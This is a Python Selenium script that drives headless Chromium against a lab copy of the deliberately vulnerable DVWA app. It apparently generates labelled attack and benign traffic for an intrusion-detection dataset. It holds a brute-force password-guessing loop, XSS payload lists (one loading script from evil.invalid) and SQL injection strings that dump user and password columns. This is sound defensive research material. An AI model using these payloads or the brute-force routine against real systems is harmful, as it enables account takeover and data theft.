"""DVWA lab driver: a real headless Chromium, driven by Selenium, against the real DVWA 1.10 victim.

Usage: dvwa_driver.py <lab> <mode>
  lab bruteforce: modes attack (GET guesses on /vulnerabilities/brute/), attack-post (POST guesses on login.php),
                  attack-slow (GET guesses one every 5 s), benign (one user, 2 typos then the right password, browsing)
  lab xss:        modes attack (reflected XSS typed in the name field), attack-stored (guestbook XSS),
                  attack-dom (DOM XSS in the default parameter), benign (ordinary names and guestbook messages)
  lab sqli:       modes attack (SQL injection typed in the id field, security low, GET),
                  attack-blind (blind SQLi page), attack-post (security medium, POST id), benign (ids 1-5 and look-alikes)
Stands in for the CIC-IDS2017 "in-house Selenium framework": the browser fills and submits DVWA's own forms.
Every payload is a detection string against a lab-only DVWA; nothing leaves the internal lab network.
Exits 0 on success, 2 on an unknown lab/mode, 3 when DVWA never came up.
"""
import sys
import time
import urllib.request

from selenium import webdriver
from selenium.common.exceptions import (NoAlertPresentException, NoSuchElementException,
                                        UnexpectedAlertPresentException, WebDriverException)
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By

BASE = "http://victim"
LAB, MODE = sys.argv[1], sys.argv[2]

def wait_up():
    for _ in range(120):
        try:
            with urllib.request.urlopen(BASE + "/login.php", timeout=3) as r:
                if r.status == 200:
                    return
        except Exception:
            pass
        time.sleep(1)
    sys.exit(3)

def browser():
    o = webdriver.ChromeOptions()
    for a in ("--headless=new", "--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu",
              "--no-first-run", "--disable-background-networking", "--disable-component-update",
              "--disable-sync", "--disable-default-apps", "--disable-features=Translate,OptimizationHints"):
        o.add_argument(a)
    o.binary_location = "/usr/bin/chromium"
    d = webdriver.Chrome(service=Service("/usr/bin/chromedriver"), options=o)
    d.set_page_load_timeout(20)
    return d

def accept_alerts(d):
    for _ in range(5):
        try:
            d.switch_to.alert.accept()
        except NoAlertPresentException:
            return
        except WebDriverException:
            return

def get(d, path):
    try:
        d.get(BASE + path)
    except UnexpectedAlertPresentException:
        pass
    accept_alerts(d)

def submit(d, fields, button, by=By.NAME):
    for name, value in fields:
        e = d.find_element(By.NAME, name)
        e.clear()
        e.send_keys(value)
    try:
        d.find_element(by, button).click() if by == By.NAME else d.find_element(By.CSS_SELECTOR, button).click()
    except UnexpectedAlertPresentException:
        pass
    accept_alerts(d)

def nav_submit(d, path, fields, button, by=By.NAME):
    """Navigate to the form page, fill it and submit. Re-navigate because a prior
    SQL error (DVWA's die()), a fired alert() or a reload can drop the form."""
    for attempt in range(3):
        get(d, path)
        try:
            submit(d, fields, button, by)
            return
        except (NoSuchElementException, UnexpectedAlertPresentException):
            accept_alerts(d)
            time.sleep(0.5)
    get(d, path)
    submit(d, fields, button, by)

def setup_and_login(d, security="low"):
    get(d, "/setup.php")
    submit(d, [], "create_db")
    time.sleep(1)
    for _ in range(3):                       # log in, retry until we leave login.php
        get(d, "/login.php")
        submit(d, [("username", "admin"), ("password", "password")], "Login")
        time.sleep(1)
        if "login.php" not in d.current_url:
            break
    get(d, "/index.php")                     # on the domain, so the cookie sticks
    d.add_cookie({"name": "security", "value": security, "path": "/"})  # DVWA reads the level from this cookie

GUESSES = ["123456", "12345", "123456789", "qwerty", "abc123", "football", "monkey", "letmein", "111111",
           "1234567", "dragon", "baseball", "sunshine", "iloveyou", "trustno1", "princess", "admin123",
           "welcome", "shadow", "superman", "michael", "master", "jennifer", "hunter", "freedom", "whatever",
           "qazwsx", "ninja", "mustang", "batman", "starwars", "654321", "pass", "access", "flower", "hello",
           "charlie", "donald", "loveme", "zaq1zaq1"]

def bruteforce(d):
    if MODE == "attack":
        setup_and_login(d)
        for pw in GUESSES + ["password"]:
            nav_submit(d, "/vulnerabilities/brute/", [("username", "admin"), ("password", pw)], "Login")
            time.sleep(0.3)
    elif MODE == "attack-slow":
        setup_and_login(d)
        get(d, "/vulnerabilities/brute/")
        for pw in GUESSES[:30]:
            submit(d, [("username", "admin"), ("password", pw)], "Login")
            time.sleep(5)
    elif MODE == "attack-post":
        get(d, "/setup.php")
        submit(d, [], "create_db")
        time.sleep(1)
        for pw in GUESSES + ["password"]:
            get(d, "/logout.php")   # unauthenticated, so login.php shows the form and a fresh user_token
            nav_submit(d, "/login.php", [("username", "admin"), ("password", pw)], "Login")
            time.sleep(0.2)
    elif MODE == "benign":
        get(d, "/setup.php")
        submit(d, [], "create_db")
        time.sleep(1)
        for pw in ("pasword", "Password", "password"):          # two typos, then the right password
            get(d, "/login.php")
            submit(d, [("username", "admin"), ("password", pw)], "Login")
            time.sleep(2)
        for p in ("/index.php", "/instructions.php", "/about.php", "/vulnerabilities/brute/"):
            get(d, p)
            time.sleep(1)
        for pw in ("letmein", "password"):                        # the user tries the brute-force page once wrong, once right
            submit(d, [("username", "admin"), ("password", pw)], "Login")
            time.sleep(3)
        get(d, "/vulnerabilities/csrf/")
        submit(d, [("password_new", "password"), ("password_conf", "password")], "Change")
        get(d, "/logout.php")
    else:
        sys.exit(2)

XSS_REFLECTED = ["<script>alert(1)</script>", "<script>alert(document.cookie)</script>",
                 "<ScRiPt>alert('XSS')</ScRiPt>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>",
                 "<body onload=alert('xss')>", "\"><script>alert(String.fromCharCode(88,83,83))</script>",
                 "<iframe src=\"javascript:alert(1)\"></iframe>", "<a href=\"javascript:alert(1)\">click</a>",
                 "<div onmouseover=\"alert(1)\">hover</div>", "<script src=http://evil.invalid/x.js></script>",
                 "<IMG SRC=javascript:alert('XSS')>"]
XSS_STORED = ["<script>alert(1)</script>", "<script>alert(document.cookie)</script>",
              "<img src=x onerror=alert(1)>", "<svg/onload=alert('stored')>", "<b onmouseover=alert(1)>hi</b>"]
XSS_DOM = ["English<script>alert(1)</script>", "<script>alert(document.cookie)</script>",
           "French<img src=x onerror=alert(1)>", "</option></select><svg onload=alert(1)>"]

def xss(d):
    setup_and_login(d)
    if MODE == "attack":
        for p in XSS_REFLECTED:
            nav_submit(d, "/vulnerabilities/xss_r/", [("name", p)], "input[type=submit]", by=By.CSS_SELECTOR)
            time.sleep(1)
    elif MODE == "attack-stored":
        for n, p in enumerate(XSS_STORED):
            nav_submit(d, "/vulnerabilities/xss_s/", [("txtName", "test%d" % n), ("mtxMessage", p)], "btnSign")
            time.sleep(1)
    elif MODE == "attack-dom":
        import urllib.parse
        for p in XSS_DOM:
            get(d, "/vulnerabilities/xss_d/?default=" + urllib.parse.quote(p, safe=""))
            time.sleep(1)
    elif MODE == "benign":
        for name in ("Alice", "Bob O'Reilly", "a < b and c > d", "Jean-Pierre & Marie", "script kiddie", "100% ok"):
            nav_submit(d, "/vulnerabilities/xss_r/", [("name", name)], "input[type=submit]", by=By.CSS_SELECTOR)
            time.sleep(1)
        for n, m in (("Ann", "Great site, thanks!"), ("Tom", "I read the javascript tutorial"),
                     ("Eve", "x < 3 and y > 4; onload= is an attribute")):
            nav_submit(d, "/vulnerabilities/xss_s/", [("txtName", n), ("mtxMessage", m)], "btnSign")
            time.sleep(1)
        for lang in ("English", "French", "Spanish", "German"):
            get(d, "/vulnerabilities/xss_d/?default=" + lang)
            time.sleep(1)
    else:
        sys.exit(2)

SQLI = ["1'", "1' or '1'='1", "%' or '0'='0", "1' or 1=1#", "1' order by 1#", "1' order by 3#",
        "1' union select 1,2#", "1' union select user(),database()#", "1' union select null,version()#",
        "1' union select table_name,null from information_schema.tables where table_schema=database()#",
        "1' union select column_name,null from information_schema.columns where table_name='users'#",
        "1' union select user,password from users#", "1' and 1=1#", "1' and 1=2#",
        "-1' UNION ALL SELECT concat(user,0x3a,password),2 FROM users-- -"]
SQLI_BLIND = ["1' and 1=1#", "1' and 1=2#", "1' and length(database())=4#",
              "1' and substring(version(),1,1)='5'#", "1' and (select count(*) from users)>0#",
              "1' and sleep(2)#", "1' and ascii(substr(database(),1,1))>97#"]
SQLI_POST = ["1 or 1=1", "1 union select user,password from users", "1 order by 3",
             "1 union select null,version()", "1 and sleep(1)"]

def sqli(d):
    if MODE in ("attack", "attack-blind", "benign"):
        setup_and_login(d)
    if MODE == "attack":
        for p in SQLI:
            nav_submit(d, "/vulnerabilities/sqli/", [("id", p)], "Submit")
            time.sleep(1)
    elif MODE == "attack-blind":
        for p in SQLI_BLIND:
            nav_submit(d, "/vulnerabilities/sqli_blind/", [("id", p)], "Submit")
            time.sleep(1)
    elif MODE == "attack-post":
        setup_and_login(d, "medium")
        for p in SQLI_POST:
            # medium level shows a drop-down: the attacker rewrites the option value, as an intercepting proxy would
            for attempt in range(3):
                get(d, "/vulnerabilities/sqli/")
                try:
                    d.execute_script("var s=document.querySelector('select[name=id]'); s.options[0].value=arguments[0]; s.selectedIndex=0;", p)
                    d.find_element(By.NAME, "Submit").click()
                    break
                except (NoSuchElementException, UnexpectedAlertPresentException):
                    accept_alerts(d); time.sleep(0.5)
            accept_alerts(d)
            time.sleep(1)
    elif MODE == "benign":
        for i in ("1", "2", "3", "4", "5", "1"):
            nav_submit(d, "/vulnerabilities/sqli/", [("id", i)], "Submit")
            time.sleep(1)
        for i in ("1", "3", "9"):
            nav_submit(d, "/vulnerabilities/sqli_blind/", [("id", i)], "Submit")
            time.sleep(1)
        for name in ("O'Brien", "select a size", "union station", "Tom and Jerry or Mickey"):
            nav_submit(d, "/vulnerabilities/xss_r/", [("name", name)], "input[type=submit]", by=By.CSS_SELECTOR)
            time.sleep(1)
        nav_submit(d, "/vulnerabilities/xss_s/", [("txtName", "Kim"), ("mtxMessage", "Please select 1 or 2 from the union menu - thanks")], "btnSign")
    else:
        sys.exit(2)

def main():
    time.sleep(2)
    wait_up()
    d = browser()
    try:
        {"bruteforce": bruteforce, "xss": xss, "sqli": sqli}.get(LAB, lambda _d: sys.exit(2))(d)
    finally:
        d.quit()
    print("done", LAB, MODE)

main()
